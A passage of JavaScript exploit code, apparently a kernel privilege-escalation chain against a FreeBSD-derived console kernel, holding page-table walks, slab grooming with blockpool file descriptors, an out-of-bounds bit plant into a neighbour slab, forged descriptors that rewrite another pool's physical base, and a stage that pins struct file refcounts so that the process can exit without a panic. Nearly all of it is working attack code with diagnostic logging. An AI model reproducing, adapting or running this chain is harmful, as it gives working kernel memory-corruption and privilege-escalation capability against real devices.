      if (!mm.ok) { o.err = "level " + L + " table page: " + mm.err; return o; }
      p.read4(mm.va.add32(0x800));
      var e = QWf(mm.va, mm.off);
      o.path.push("L" + L + "[" + idx + "]=" + e.s);
      if ((e.lo & 1) === 0) { o.err = "level " + L + " entry not present"; return o; }
      var frame = ((e.hi & 0xfffff) * 4294967296) + ((e.lo & 0xfffff000) >>> 0);
      if (L > 0 && L < 3 && (e.lo & 0x80) !== 0) {
        var msk = (L === 1) ? 0x3fffffff : 0x1fffff;
        o.phys = (frame - (frame % (msk + 1))) + (lo & msk);
        o.large = (L === 1) ? "1GiB" : "2MiB"; o.ok = true; return o;
      }
      tbl = frame;
    }
    o.phys = tbl + (lo & 0xfff);
    o.ok = true;
    return o;
  }
  // ---- the stage itself, callable more than once --------------------
  function srRun(fdList, tag) {
    try {
      var RAx = out.RAref;
      if (!fdList || !fdList.length) {
        if (sr.VERDICT === "NOT-RUN") { sr.VERDICT = "NOTHING-OPEN"; sr.SAFE = true;
          CK("SR-VERDICT", tag + ": no pool open -- 82627DA0 never runs"); }
        return;
      }
      if (sr.SAFE === true && sr.method) {
        CK("SR-SKIP", tag + ": already safe by " + sr.method
           + " -- the destructor cannot reach the release walk, so there "
           + "is nothing left to neutralise object by object");
        return;
      }
      if (!RAx || !RAx.MAPP || !RAx.OURS || !RAx.QWR) {
        sr.VERDICT = "NO-WINDOW"; sr.SAFE = false;
        sr.HALT = "the physical window or our struct proc was never "
                + "established, so " + fdList.length + " open pool(s) cannot "
                + "be neutralised. DO NOT start anything that kills this "
                + "process.";
        CK("SR-STOP", tag + ": " + sr.HALT); return;
      }
      sr.ran = true;
      var MAPPf = RAx.MAPP, QWf = RAx.QWR, DHx = RAx.DHI;

      // =================================================================
      // WHY THIS STAGE NO LONGER TOUCHES THE POOL OBJECT AT ALL
      //
      // The pool is malloc(66688) -> kmem_malloc -> a KVA, so reaching it
      // needs a four-level page-table walk, and every level costs reaim
      // rounds that the engine ran out of twice (fire BG: "level 1 table
      // page: freeB 0x0 != wanted 0x1").
      //
      // But the destructor is only ever reached through
      //   fdescfree -> closef -> fdrop -> (f_count hits 0) -> _fdrop
      //     -> fo_close == 8262CF30
      //         8262cf37  mov rdi,[rax]            ; fp->f_data = the pool
      //         8262cf46  lock xadd [rdi+58h],eax  ; pool refcount
      //         8262cf4b  cmp eax,1
      //         8262cf50  call 82627DA0            ; the DMEM release walk
      // so pinning the FILE's refcount stops the chain one step earlier,
      // and struct file is a UMA object -- a DMAP pointer, reachable with
      // no walk whatsoever. This is 14.02's move (pin the refcount, close
      // nothing) applied to the object that is actually in reach.
      //
      // THE LAYOUT IS MEASURED, NOT ASSUMED. finit == 822C5680 is
      //     mov [rdi],rcx / mov [rdi+24h],esi / mov [rdi+20h],dx
      //     xchg r8,[rdi+8]
      // => f_data +0x00, f_ops +0x08, f_type +0x20 (word), f_flag +0x24;
      // and blockpool_create == 82628050 calls
      //     finit(fp, flag, 17, pool, off_FFFFFFFF83C77D10)
      //     __sync_fetch_and_add(fp + 40, -1)
      // => f_type is exactly 17, f_ops is exactly off_FFFFFFFF83C77D10
      //    (rva 0x1A77D10), and f_count is at +0x28 (= 40).
      // =================================================================
      var FOPS = -1;
      if (out.KXSELF && out.KXSELF.txt)
        FOPS = (((out.KXSELF.txt >>> 0) + 0x1A77D10) >>> 0);
      else if (RAx.slide && RAx.slide.slide)
        FOPS = (((0x83C77D10 + (parseInt(RAx.slide.slide, 16) >>> 0)) >>> 0));
      sr.fops_expect = (FOPS < 0) ? null : hx(0xffffffff, FOPS);

      var srBad = 0, srRun_n = 0;
      for (var sv = 0; sv < sr.recs.length; sv++) sr.recs[sv]._live = false;

      // ---- PASS 1: resolve fd -> struct file, DMAP only ---------------
      for (var si = 0; si < fdList.length; si++) {
        var sfd = fdList[si];
        if (sr.done["f" + sfd]) continue;
        srRun_n++;
        var rec = { fd: sfd, pass: tag, OK: false };
        sr.recs.push(rec);
        var srOfsRec = RAx.FDOF(parseInt(RAx.OURS.phys, 16) >>> 0, "sr" + tag);
        if (!srOfsRec.ok) { rec.err = "filedesc: " + srOfsRec.err; srBad++;
          CK("SR-REJECT", "fd" + sfd + " " + rec.err); continue; }
        var srOfs = srOfsRec.slots[0];
        rec.fd_ofiles = srOfs.s;
        if (srOfs.hi !== DHx) { rec.err = "fd_ofiles is not DMAP: " + srOfs.s;
          srBad++; CK("SR-REJECT", "fd" + sfd + " " + rec.err); continue; }
        var mSlot = MAPPf(((srOfs.lo >>> 0) + sfd * 8) >>> 0, "sro" + sfd);
        if (!mSlot.ok) { rec.err = "fd slot page: " + mSlot.err; srBad++;
          CK("SR-REJECT", "fd" + sfd + " " + rec.err); continue; }
        p.read4(mSlot.va.add32(0x800));
        var sFP = QWf(mSlot.va, mSlot.off);
        rec.file = sFP.s;
        if (sFP.hi !== DHx) { rec.err = "struct file * is not DMAP: " + sFP.s;
          srBad++; CK("SR-REJECT", "fd" + sfd + " " + rec.err); continue; }
        var mFile = MAPPf(sFP.lo >>> 0, "srf" + sfd);
        if (!mFile.ok) { rec.err = "struct file page: " + mFile.err; srBad++;
          CK("SR-REJECT", "fd" + sfd + " " + rec.err); continue; }
        if (mFile.off + 0x2c > 0x10000) {
          rec.err = "struct file straddles the 64 KiB window"; srBad++;
          CK("SR-REJECT", "fd" + sfd + " " + rec.err); continue; }
        p.read4(mFile.va.add32(0x800));
        rec.file_phys = h32((sFP.lo >>> 0));
        rec._base = mFile.va.add32(mFile.off);
        rec._live = true;
      }

      // ---- PASS 2: evict, identify, pin -------------------------------
      // MEASURED fire BG: fd53's window answered activeB 0x337 while the
      // ioctl bracketed it 0x338 .. 0x338 -- BELOW both, so that was a
      // stale clean cache line, not drift. Every read below is taken
      // after an 8 MiB WB stream.
      srEvict();
      for (var sj = 0; sj < sr.recs.length; sj++) {
        var rec2 = sr.recs[sj];
        if (!rec2._live || sr.done["f" + rec2.fd]) continue;
        var sfd2 = rec2.fd, fB = rec2._base;
        var fData = { hi: p.read4(fB.add32(0x04)) >>> 0,
                      lo: p.read4(fB.add32(0x00)) >>> 0 };
        var fOps  = { hi: p.read4(fB.add32(0x0C)) >>> 0,
                      lo: p.read4(fB.add32(0x08)) >>> 0 };
        var fType = p.read4(fB.add32(0x20)) & 0xffff;
        var fCnt  = p.read4(fB.add32(0x28)) >>> 0;
        rec2.f_data  = hx(fData.hi, fData.lo);
        rec2.f_ops   = hx(fOps.hi, fOps.lo);
        rec2.f_type  = fType;
        rec2.f_count = h32(fCnt);

        var why = [];
        if (fType !== 17)
          why.push("f_type " + fType + " != 17");
        if (FOPS >= 0) {
          if (!((fOps.hi >>> 0) === 0xffffffff && (fOps.lo >>> 0) === FOPS))
            why.push("f_ops " + rec2.f_ops + " != the blockpool fileops "
                     + sr.fops_expect);
        } else if ((fOps.hi >>> 0) !== 0xffffffff)
          why.push("f_ops is not a kernel-image pointer: " + rec2.f_ops);
        if (!((fData.hi >>> 0) === 0xffffff80 || fData.hi === DHx))
          why.push("f_data is neither KVA nor DMAP: " + rec2.f_data);
        if (!(fCnt >= 1 && fCnt <= 64))
          why.push("f_count " + rec2.f_count + " is not a live refcount");
        if (why.length) {
          rec2.err = why.join("; "); srBad++;
          CK("SR-REJECT", "fd" + sfd2 + " the object at " + rec2.file_phys
             + " is not this pool's struct file -- " + rec2.err);
          continue;
        }

        p.write4(fB.add32(0x28), 0x40000000);
        srEvict();
        rec2.after = h32(p.read4(fB.add32(0x28)) >>> 0);

        // Kernel-side proof that the dword we wrote IS f_count: dup(2)
        // takes a reference through a completely different code path, so
        // the value must come back exactly one higher, and close() must
        // put it back. A stale line or a wrong offset cannot do that.
        rec2.dup = null; rec2.DUPPROOF = null;
        if (WANT[41] && WANT[6]) {
          var dfd2 = callAddr(WANT[41].addr, sfd2).i32 | 0;
          if (dfd2 >= 0) {
            srEvict();
            var cUp = p.read4(fB.add32(0x28)) >>> 0;
            callAddr(WANT[6].addr, dfd2);
            srEvict();
            var cDn = p.read4(fB.add32(0x28)) >>> 0;
            rec2.dup = "dup -> " + h32(cUp) + ", close -> " + h32(cDn);
            rec2.DUPPROOF = (cUp === 0x40000001 && cDn === 0x40000000);
          } else rec2.dup = "dup failed errno=" + E();
        }

        rec2.alive = "" + cnt(sfd2);
        rec2.OK = (rec2.after === "0x40000000")
               && (rec2.alive.split(",").length === 4)
               && (rec2.DUPPROOF !== false);
        if (!rec2.OK) srBad++; else sr.done["f" + sfd2] = true;
        CK("SR-PIN", "fd" + sfd2 + " struct file " + rec2.file + " at "
           + rec2.file_phys + " -- f_type 17, f_ops " + rec2.f_ops
           + " == blockpool fileops, f_data " + rec2.f_data
           + ".  f_count " + rec2.f_count + " -> " + rec2.after
           + (rec2.dup ? ("; " + rec2.dup
                          + " DUPPROOF=" + rec2.DUPPROOF) : "")
           + "; the fd still answers 0x4010A802 (" + rec2.alive
           + ") so fdrop never reaches fo_close and 82627DA0 never runs."
           + "  OK=" + rec2.OK);
      }

      var stillBad = 0, seen = {};
      for (var rz = 0; rz < sr.recs.length; rz++) {
        var fz = sr.recs[rz].fd;
        if (seen["f" + fz]) continue;
        if (sr.done["f" + fz]) { seen["f" + fz] = 1; continue; }
        seen["f" + fz] = 1; stillBad++;
      }
      sr.bad = stillBad;
      sr.SAFE = (stillBad === 0);
      sr.VERDICT = sr.SAFE ? "SAFE-TO-DIE" : "NOT-SAFE";
      CK("SR-VERDICT", tag + ": " + srRun_n + " pool(s) examined, "
         + (srRun_n - srBad) + " neutralised this pass, " + stillBad
         + " still unsafe overall -- " + sr.VERDICT);
    } catch (srEx) {
      sr.EXC = "" + srEx; sr.SAFE = false; sr.VERDICT = "EXCEPTION";
      CK("SR-EXC", tag + ": " + srEx);
    }
    try { window.__SR_SAFE = !!sr.SAFE; window.__SR = sr; } catch (srE2) { }
  }


  try {
    var rows = [], WIN = null;

    // ---- the mapped neighbourhood -----------------------------------
    var gpool = [];
    for (var g = 0; g < 44; g++) {
      var gf = callAddr(WANT[653].addr, 0).i32|0;
      if (gf < 0) break;
      gpool.push(gf);
    }
    out.A_neighbourhood = { opened: gpool.length, closed: 0,
      why: "kept OPEN. Closing them puts their 0x14000 slabs on the per-CPU "
         + "qcache LIFO, so the next opens pop in REVERSE order (A+0x14000 is "
         + "then not V) and once the bucket drains A lands on fresh KVA with "
         + "nothing mapped above it -- that is the Fatal trap 12 at "
         + "A+0x14278 the Fire P checkpoints pinned." };
    CK("NEIGHBOURHOOD", gpool.length + " pools opened and kept open; "
       + "first fd " + (gpool.length ? gpool[0] : -1)
       + " last fd " + (gpool.length ? gpool[gpool.length-1] : -1));
    if (gpool.length < 8) {
      out.HALTED = "only " + gpool.length + " neighbourhood pools opened -- "
                 + "refusing to issue an OOB write without a mapped neighbour";
      CK("HALT", out.HALTED);
    }

    for (var ii = 0; ii < NP && WIN === null && !out.HALTED; ii++) {
      var P = PR[ii], row = { pair: P.pair, close_order: P.close_order,
                              M1: P.M1, Hgate: P.Hgate, expect_array: P.expect_array };
      CK("PAIR", "pair " + P.pair + " " + P.close_order + " begins");
      if (!P.Hgate_free) { row.SKIP = "gate H not free -- no write issued";
        CK("PAIR-SKIP", "pair " + P.pair + " gate H not free"); rows.push(row); continue; }

      row.groom = "shared run of " + gpool.length + " pools, NONE closed "
                + "-- A/V/W come from fresh ascending slab space";

      // pools opened back to back so the qcache hands out adjacent slabs:
      // A, then (SLABS-1) untouched fillers, then V, then W. For SLABS=1
      // this is the proven A/V/W triple; for SLABS>1 V sits SLABS*0x14000
      // above A while W stays one slab above V.
      var Afd = callAddr(WANT[653].addr, 0).i32|0;
      var gapFds = [];
      for (var dg = 0; dg < SLABS - 1; dg++) {
        var dfd2 = callAddr(WANT[653].addr, 0).i32|0;
        if (dfd2 < 0) break;
        gapFds.push(dfd2);
      }
      var Vfd = callAddr(WANT[653].addr, 0).i32|0;
      var Wfd = callAddr(WANT[653].addr, 0).i32|0;
      row.fds = { A: Afd, V: Vfd, W: Wfd, gap: gapFds };
      // pushed in reverse so the teardown walks the run from the top down,
      // which frees a slab only after the slab above it is already gone.
      if (Wfd >= 0) pools.push(Wfd);
      if (Vfd >= 0) pools.push(Vfd);
      for (var dgi = gapFds.length - 1; dgi >= 0; dgi--) pools.push(gapFds[dgi]);
      if (Afd >= 0) pools.push(Afd);
      if (Afd < 0 || gapFds.length !== SLABS - 1 || Vfd < 0 || Wfd < 0) {
        row.SKIP = "a pool did not open";
        CK("PAIR-SKIP", "pair " + P.pair + " pool open failed"); rows.push(row); continue; }
      row.W_empty = cnt(Wfd);
      CK("POOLS", "pair " + P.pair + " A=" + Afd + " V=" + Vfd + " W=" + Wfd
         + (SLABS > 1 ? (" gap=" + gapFds.length + " [" + gapFds.join(",") + "]") : "")
         + " W counters " + row.W_empty);

      row.prime = { blk: P.Vprime, bit: P.Vprimebit };
      row.prime.imp = imp(Vfd, P._Vprime, 1); row.prime.c1 = cnt(Vfd);
      if (row.prime.imp.rc !== 0) { row.SKIP = "V prime import";
        CK("PAIR-SKIP", "pair " + P.pair + " prime import errno "
           + row.prime.imp.errno); rows.push(row); continue; }
      var pmv = mp(Vfd, 0x200000);
      row.prime.mmap = pmv.ok ? pmv.raw : ("FAIL " + pmv.errno); row.prime.c2 = cnt(Vfd);
      if (!pmv.ok) { row.SKIP = "V prime mmap";
        CK("PAIR-SKIP", "pair " + P.pair + " prime mmap failed"); rows.push(row); continue; }
      row.prime.munmap = callAddr(WANT[73].addr, pmv.va, 0x200000).i32|0;
      row.prime.c3 = cnt(Vfd);
      if (!/^0x0,0x1,0x0,0x0$/.test(row.prime.c3)) { row.SKIP = "V not primed, c3=" + row.prime.c3;
        CK("PAIR-SKIP", "pair " + P.pair + " not primed " + row.prime.c3);
        rows.push(row); continue; }
      CK("PRIMED", "pair " + P.pair + " V primed " + row.prime.c3);

      row.A = {};
      row.A.imp = imp(Afd, P._kb, 3); row.A.c1 = cnt(Afd);
      if (row.A.imp.rc !== 0) { row.SKIP = "A import";
        CK("PAIR-SKIP", "pair " + P.pair + " A import errno " + row.A.imp.errno);
        rows.push(row); continue; }
      var am = mpS(Afd, "pair " + P.pair + " A");
      row.A.maplen = am.ok ? h32(am.len) : null;
      row.A.ladder = am.ladder;
      row.A.mmap = am.ok ? am.raw : ("FAIL " + am.errno); row.A.c2 = cnt(Afd);
      if (!am.ok) { row.SKIP = "A mmap";
        CK("PAIR-SKIP", "pair " + P.pair + " A mmap failed"); rows.push(row); continue; }
      CK("A-654", "pair " + P.pair + " about to 654 A at " + am.raw + " len 0x20000");
      row.A.map654 = callAddr(WANT[654].addr, am.va, 0x20000, 3, PROT, 0).i32|0;
      if (row.A.map654 !== 0) row.A.errno654 = E();
      row.A.c3 = cnt(Afd);
      if (row.A.map654 !== 0) { row.SKIP = "A 654";
        CK("PAIR-SKIP", "pair " + P.pair + " A 654 rc " + row.A.map654);
        rows.push(row); continue; }
      // marker well clear of descriptor[0..7] at Ava+0..0x1C
      p.write4(am.va.add32(0x400), (0xA0DE0000 | P.pair) >>> 0);
      row.A.marker = h32(p.read4(am.va.add32(0x400)));
      row.A.base_before_V = dws(am.va, 16);
      if (row.A.marker !== h32((0xA0DE0000 | P.pair) >>> 0)) {
        row.SKIP = "A marker did not read back";
        CK("PAIR-SKIP", "pair " + P.pair + " marker " + row.A.marker);
        rows.push(row); continue; }
      CK("A-READY", "pair " + P.pair + " marker " + row.A.marker + " at Ava+0x400");

      CK("GATE-IMPORT", "pair " + P.pair + " OOB import H=" + P.Hgate
         + " -> A+0x" + (0x8278 + idxA*8).toString(16)
         + " = V+0x" + (0x8278 + idxA*8 - SLABS*0x14000).toString(16)
         + " bit " + P.M1bit);
      row.gate_oob = imp(Afd, P._Jgate, 1);
      row.A_cnt_after_gate = cnt(Afd);
      if (row.gate_oob.rc !== 0) { row.SKIP = "gate import failed";
        CK("PAIR-SKIP", "pair " + P.pair + " gate import errno " + row.gate_oob.errno);
        rows.push(row); continue; }
      CK("GATE-DONE", "pair " + P.pair + " plant issued, A " + row.A_cnt_after_gate);

      row.V = {};
      row.V.imp = imp(Vfd, P._b0, NORD); row.V.c1 = cnt(Vfd);
      if (row.V.imp.rc !== 0) { row.SKIP = "V import";
        CK("PAIR-SKIP", "pair " + P.pair + " V import errno " + row.V.imp.errno);
        rows.push(row); continue; }
      var vm = mpL(Vfd, NORD * 0x10000, "pair " + P.pair + " V");
      row.V.maplen = vm.ok ? h32(vm.len) : null;
      row.V.ladder = vm.ladder;
      row.V.mmap = vm.ok ? vm.raw : ("FAIL " + vm.errno); row.V.c2 = cnt(Vfd);
      if (!vm.ok) { row.SKIP = "V mmap";
        CK("PAIR-SKIP", "pair " + P.pair + " V mmap failed"); rows.push(row); continue; }
      CK("V-654", "pair " + P.pair + " about to 654 V at " + vm.raw
         + " len 0x" + (NORD * 0x10000).toString(16)
         + " -- this consumes the planted bit if V is at A+0x"
         + (SLABS * 0x14000).toString(16));
      row.V.map654 = callAddr(WANT[654].addr, vm.va, NORD * 0x10000,
                              3, PROT, 0).i32|0;
      if (row.V.map654 !== 0) row.V.errno654 = E();
      row.V.c3 = cnt(Vfd);
      CK("V-654-DONE", "pair " + P.pair + " rc " + row.V.map654 + " V " + row.V.c3);

      // eight snapshots: the userland view of the page is not coherent on the
      // first read -- Fire L saw lanes 2 and 3 only, and only on read 2.
      var snaps = [], hits = {}, nhit = 0;
      for (var sn = 0; sn < 8; sn++) {
        var sx = dws(am.va, 16);
        var sig = sx.slice(0, 8).join(",");
        var seen = false;
        for (var sy = 0; sy < snaps.length; sy++)
          if (snaps[sy].sig === sig) { snaps[sy].n++; seen = true; }
        if (!seen) snaps.push({ n: 1, sig: sig, read: sn, dwords: sx });
        for (var lk = 0; lk < 8; lk++)
          if (sx[lk] === P.expect_array[lk] && !hits[lk]) { hits[lk] = true; nhit++; }
        p.read4(am.va.add32(0x800));
      }
      row.snapshots = snaps;
      var hl = [];
      for (var hk = 0; hk < 8; hk++) if (hits[hk]) hl.push(hk);
      row.lanes_matched = hl; row.lane_count = nhit;
      row.GATE = (row.V.map654 === 0) && (nhit > 0);
      CK("GATE-VERDICT", "pair " + P.pair + " lanes " + (hl.length ? hl.join("/") : "none")
         + " GATE=" + row.GATE);
      rows.push(row);
      if (row.GATE) WIN = { i: ii, Afd: Afd, Vfd: Vfd, Wfd: Wfd,
                            Gap: gapFds, Ava: am.va, Vva: vm.va };
    }
    out.F_pairs = rows;
    out.F_GATE = WIN === null ? null : { pair: PR[WIN.i].pair,
      close_order: PR[WIN.i].close_order, fds: { A: WIN.Afd, V: WIN.Vfd, W: WIN.Wfd,
        gap: WIN.Gap },
      Ava: hx(WIN.Ava.hi, WIN.Ava.lo), Vva: hx(WIN.Vva.hi, WIN.Vva.lo) };
    out.F_reading = WIN === null
      ? "no pair reached GATE: neither polarity put V at A+0x"
        + (SLABS * 0x14000).toString(16) + ". Nothing "
      + "beyond the one-bit plants was written, and no 826289E0 was driven."
      : "GATE PASSED on pair " + PR[WIN.i].pair + " (" + PR[WIN.i].close_order
      + " close). [V+0x138] is the page A maps at Ava+0, so 826289E0 now takes "
      + "descriptors written from userland.";

    // ===================== THE RELEASE WRAP ==========================
    // Replaces Fire S's single-bit triple probe. Same index family, proven
    // live: 0x1005EEFF -> idx 0x17BB -> W+0x50 set bit 31 of W's activeB.
    var IDX_B = 0x17B7;
    var WRAP = [];
    for (var wb0 = 0x10; wb0 <= 0x3F; wb0++)
      WRAP.push((ST_LIVE | (IDX_B << 6) | wb0) >>> 0);
    var NWRAP = WRAP.length;                  // 48 -> [W+0x30] |= 0xFFFF...0000
    var BB = 0x2800;                 // idx 0x2800 + k = qword k of W's bitmap B
    // ---- CONTIGUOUS, AIMED. Fire X used desc = pn*32+1, a 2 MiB-spaced
    // sample; Fire Y uses desc = DESC0 + pn so the 654 maps one unbroken
    // 11.875 MiB window at AIM_PHYS. f13_kmax already asserted that every
    // forged k is strictly below W's real leaf qword, so nothing is truncated
    // here -- the plan either passed the gate or nothing fired at all.
    var JW_REAL = PR.length ? PR[0]._Jw : -1;
    var NPROBE = NSWEEP;
    var PROBES = [], leafSeen = {}, lvl1Seen = {}, lvl2Seen = {};
    for (var pn = 0; pn < NPROBE; pn++) {
      var dsc = _descOf(pn);
      var kk2 = dsc >>> 6, bb2 = dsc & 63;
      PROBES.push({ n: pn, k: kk2, bit: bb2, desc: dsc,
                    phys: "0x" + _physOf(pn).toString(16),
                    mib: Math.floor(_physOf(pn) / 1048576) });
      leafSeen[kk2 + ":" + bb2] = [kk2, bb2];
      lvl1Seen[(0x1000 + (kk2 >>> 6)) + ":" + (kk2 & 63)] = [0x1000 + (kk2 >>> 6), kk2 & 63];
      lvl2Seen[(kk2 >>> 6)] = kk2 >>> 6;
    }
    // lvl2 first, then lvl1, then the leaves. Order does not matter for
    // correctness -- 826289E0's propagation on a zero qword writes into V's
    // own slab slack, never into W -- but it keeps the dump readable.
    var fl2 = [], fl1 = [], flf = [];
    for (var z2 in lvl2Seen)
      fl2.push((ST_LIVE | ((BB + 0x1040) << 6) | lvl2Seen[z2]) >>> 0);
    for (var z1 in lvl1Seen)
      fl1.push((ST_LIVE | ((BB + lvl1Seen[z1][0]) << 6) | lvl1Seen[z1][1]) >>> 0);
    for (var zf in leafSeen)
      flf.push((ST_LIVE | ((BB + leafSeen[zf][0]) << 6) | leafSeen[zf][1]) >>> 0);
    for (var a2 = 0; a2 < fl2.length; a2++) WRAP.push(fl2[a2]);
    for (var a1 = 0; a1 < fl1.length; a1++) WRAP.push(fl1[a1]);
    for (var af = 0; af < flf.length; af++) WRAP.push(flf[af]);
    // the free-counter forge goes in last; 826289E0 walks the array in order
    // and these bits are independent, so position is free.
    WRAP.push(DESC_FB);
    var NFORGE = WRAP.length - NWRAP;
    out.A_forge_shape = { n_probe: NPROBE, lvl2: fl2.length, lvl1: fl1.length,
      leaf: flf.length, total_forge: NFORGE, total_desc: WRAP.length,
      mode: "RECON", spacing: h32(SPACING), contiguous: false,
      kmax_used: PROBES.length ? PROBES[PROBES.length - 1].k : -1,
      w_real_leaf_qword: JW_REAL < 0 ? null : h32(JW_REAL >>> 6),
      matches_plan: (PROBES.length === NSWEEP)
                    && ((48 + _ncnt(leafSeen) + _ncnt(lvl1Seen)
                         + _ncnt(lvl2Seen) + 1) === NDESC_PLAN),
      span: PROBES.length
        ? (PROBES[0].phys + " .. " + PROBES[PROBES.length - 1].phys
           + " (" + PROBES[0].mib + ".." + PROBES[PROBES.length - 1].mib
           + " MiB) CONTIGUOUS")
        : "none" };
    out.A_wrap_plan = {
      n_wrap: NWRAP, n_forge: NFORGE, n_total: WRAP.length, n_probe: NPROBE,
      probe_first: PROBES.length ? PROBES[0] : null,
      probe_last: PROBES.length ? PROBES[PROBES.length - 1] : null,
      wrap_range: h32(WRAP[0]) + ".." + h32(WRAP[NWRAP - 1]),
      forge: [h32(WRAP[NWRAP]), h32(WRAP[NWRAP+1]), h32(WRAP[NWRAP+2])],
      forge_lands: ["W+0x" + (0x8278 + (BB + 0x1040) * 8 - 0x14000).toString(16),
                    "W+0x" + (0x8278 + (BB + 0x1000) * 8 - 0x14000).toString(16),
                    "W+0x" + (0x8278 + (BB + 0x0000) * 8 - 0x14000).toString(16)],
      forge_in_object: (0x8278 + (BB + 0x1040) * 8 - 0x14000) < 0x10480,
      why: "the full 48-bit wrap forces [W+0x30] to 0xFFFFFFFFFFFF0000 whatever "
         + "it held, so physical = (desc<<16) - 0x10000 with no unknown. bit 1 "
         + "so desc = 1 + n*" + DESCSTEP + " puts slot n at physical n*"
         + h32(SPACING) + ". W holds ONE real block and the mmap borrowed it, "
         + "so bitmap B has no real set bit and forged k 0x0.."
         + h32(KMAX_FORGE) + " is handed out ascending whatever its position "
         + "-- the reach bound is W's 0x10480 object, i.e. k <= 0xfff." };

    // ===================== THE TRIPLE PROBE ==========================
    if (WIN !== null) {
      keep.push(WIN.Afd); keep.push(WIN.Vfd); keep.push(WIN.Wfd);
      for (var kg = 0; kg < WIN.Gap.length; kg++) keep.push(WIN.Gap[kg]);
      var TP = { desc: h32(DESC_W),
        aim: "V+0x" + (0x8278 + IDX_W*8).toString(16) + " = W+0x50, bit 63 "
           + "= bit 31 of activeB; the destructor never reads activeB",
        W_before: cnt(WIN.Wfd), V_before: cnt(WIN.Vfd), A_before: cnt(WIN.Afd) };
      // ---- W gets its real blocks and its VA reservation FIRST ----
      // The blockpool mmap BORROWS a block out of bitmap B. Doing it before
      // the 655 means that borrow eats a REAL block (leaf qword 0x44+) and
      // leaves every forged bit intact, with freeB == NPROBE for the sweep.
      // ⭐ ONE real block, not NPROBE+1. The mmap below borrows it into
      // activeA, so bitmap B is left with NO real set bit and the tzcnt descent
      // has nothing to prefer over a forged bit at ANY leaf qword. That is what
      // lifts the reach from 246 MiB to the W-object bound of 16 GiB.
      var WPRE = { ok: false, want: 1,
        why: "one real block: the mmap borrows it, bitmap B ends up empty of "
           + "real bits, so forged bit position stops mattering" };
      WPRE.imp = imp(WIN.Wfd, PR[WIN.i]._Jw, 1);
      WPRE.c1 = cnt(WIN.Wfd);
      if (WPRE.imp.rc !== 0) {
        WPRE.err = "W import errno " + WPRE.imp.errno;
        CK("WPRE-FAIL", WPRE.err);
      } else {
        // walk the ladder down until the pool grants one. Every rung is
        // >= NSWEEP*0x10000, so the sweep's own 654 can never be starved by
        // this; only the re-aim budget shrinks.
        WPRE.ladder = [];
        for (var wl = 0; wl < WMAP_TRY.length; wl++) {
          var wtry = mp(WIN.Wfd, WMAP_TRY[wl]);
          WPRE.ladder.push(h32(WMAP_TRY[wl]) + (wtry.ok ? ":ok"
                           : (":errno" + wtry.errno)));
          if (wtry.ok) { WPRE.wmp = wtry; WMAPLEN = WMAP_TRY[wl]; break; }
        }
        if (!WPRE.wmp) WPRE.wmp = { ok: false, errno: E() };
        WPRE.maplen = h32(WMAPLEN);
        WPRE.reaim_blocks = ((WMAPLEN / 0x10000) | 0) - NSWEEP;
        WPRE.mmap = WPRE.wmp.ok ? WPRE.wmp.raw : ("FAIL " + WPRE.wmp.errno);
        CK("WPRE-LADDER", "blockpool mmap ladder " + WPRE.ladder.join(" ")
           + " => len " + WPRE.maplen + ", re-aim budget "
           + WPRE.reaim_blocks + " blocks ("
           + ((WPRE.reaim_blocks / 16) | 0) + " 16-page windows)");
        WPRE.c2 = cnt(WIN.Wfd);
        WPRE.ok = WPRE.wmp.ok;
        CK("WPRE", "W imported " + WPRE.want + " real block at "
           + h32(PR[WIN.i]._Jw) + ", mmap " + WPRE.mmap
           + " (len " + WPRE.maplen + "), counters "
           + WPRE.c1 + " -> " + WPRE.c2);
      }
      out.B_wpre = WPRE;

      // overwrite descriptor[0..47] with the wrap descriptors. The gate
      // verdict already read V's legitimate 0x1f00XXXX out of this page, so
      // the alias is proven before anything is forged.
      TP.legit_first8 = dws(WIN.Ava, 8);
      for (var wi = 0; wi < WRAP.length; wi++)
        p.write4(WIN.Ava.add32(wi * 4), WRAP[wi]);
      p.read4(WIN.Ava.add32(0x800));
      TP.wrap_readback = dws(WIN.Ava, WRAP.length);
      TP.wrap_expect_first = h32(WRAP[0]);
      TP.wrap_expect_last = h32(WRAP[WRAP.length - 1]);
      TP.wrap_n = WRAP.length;
      var okw = 0;
      for (var wj = 0; wj < WRAP.length; wj++)
        if (TP.wrap_readback[wj] === h32(WRAP[wj])) okw++;
      TP.wrap_lanes_ok = okw;
      TP.wrote = TP.wrap_readback[0];
      TP.wrote2 = TP.wrap_readback[0];
      TP.desc = h32(WRAP[0]);
      TP.desc_array = TP.wrap_readback.slice(0, 8);
      // every forged dword must carry state 01, or 82628850 panics on 10/11
      var stbad = [];
      for (var wk = 0; wk < WRAP.length; wk++)
        if ((WRAP[wk] & 0x30000000) !== 0x10000000) stbad.push(h32(WRAP[wk]));
      TP.state_violations = stbad.length ? stbad : "none";
      if (stbad.length) {
        TP.ABORT = "a forged descriptor has a panicking state field";
        CK("WRAP-ABORT", "state violations " + stbad.join(","));
      }
      if (!TP.ABORT && TP.wrap_lanes_ok < WRAP.length) {
        TP.ABORT = "only " + TP.wrap_lanes_ok + " of " + WRAP.length
                 + " forged descriptors read back -- no 655 issued";
        CK("WRAP-ABORT", TP.ABORT);
      }
      if (TP.ABORT) {
        CK("WRAP-HALT", "nothing was released, V still holds its blocks");
      } else {
        CK("WRAP-655", "driving 826289E0 with " + WRAP.length
           + " descriptors " + TP.wrap_expect_first + ".." + TP.wrap_expect_last
           + " via 655 on " + hx(WIN.Vva.hi, WIN.Vva.lo)
           + " len 0x" + (WRAP.length * 0x10000).toString(16)
           + " -- sets bits 0x10..0x3F of [W+0x30]");
        TP.arr_before = dws(WIN.Ava, 8);
        TP.rc655 = callAddr(WANT[655].addr, WIN.Vva,
                            WRAP.length * 0x10000, 0).i32|0;
        TP.errno655 = TP.rc655 === 0 ? 0 : E();
        TP.arr_after = dws(WIN.Ava, 8);
        // 82628850 clears each descriptor it emits. desc[0] == 0 means the
        // forged dword really did reach 826289E0.
        TP.EMITTED = (TP.arr_before[0] === h32(DESC_W)) && (TP.arr_after[0] === "0x0");
        if (TP.rc655 !== 0) TP.errno655 = E();
        TP.W_after = cnt(WIN.Wfd);
        TP.V_after = cnt(WIN.Vfd);
        p.read4(WIN.Ava.add32(0x800));
        TP.W_reread = cnt(WIN.Wfd);
        CK("TRIPLE-DONE", "rc655 " + TP.rc655 + " W before " + TP.W_before
           + " after " + TP.W_after);
        var wb = ("" + TP.W_before).split(","), wa = ("" + TP.W_after).split(",");
        var wr = ("" + TP.W_reread).split(",");
        TP.activeB_before = wb.length === 4 ? wb[2] : null;
        TP.activeB_after  = wa.length === 4 ? wa[2] : null;
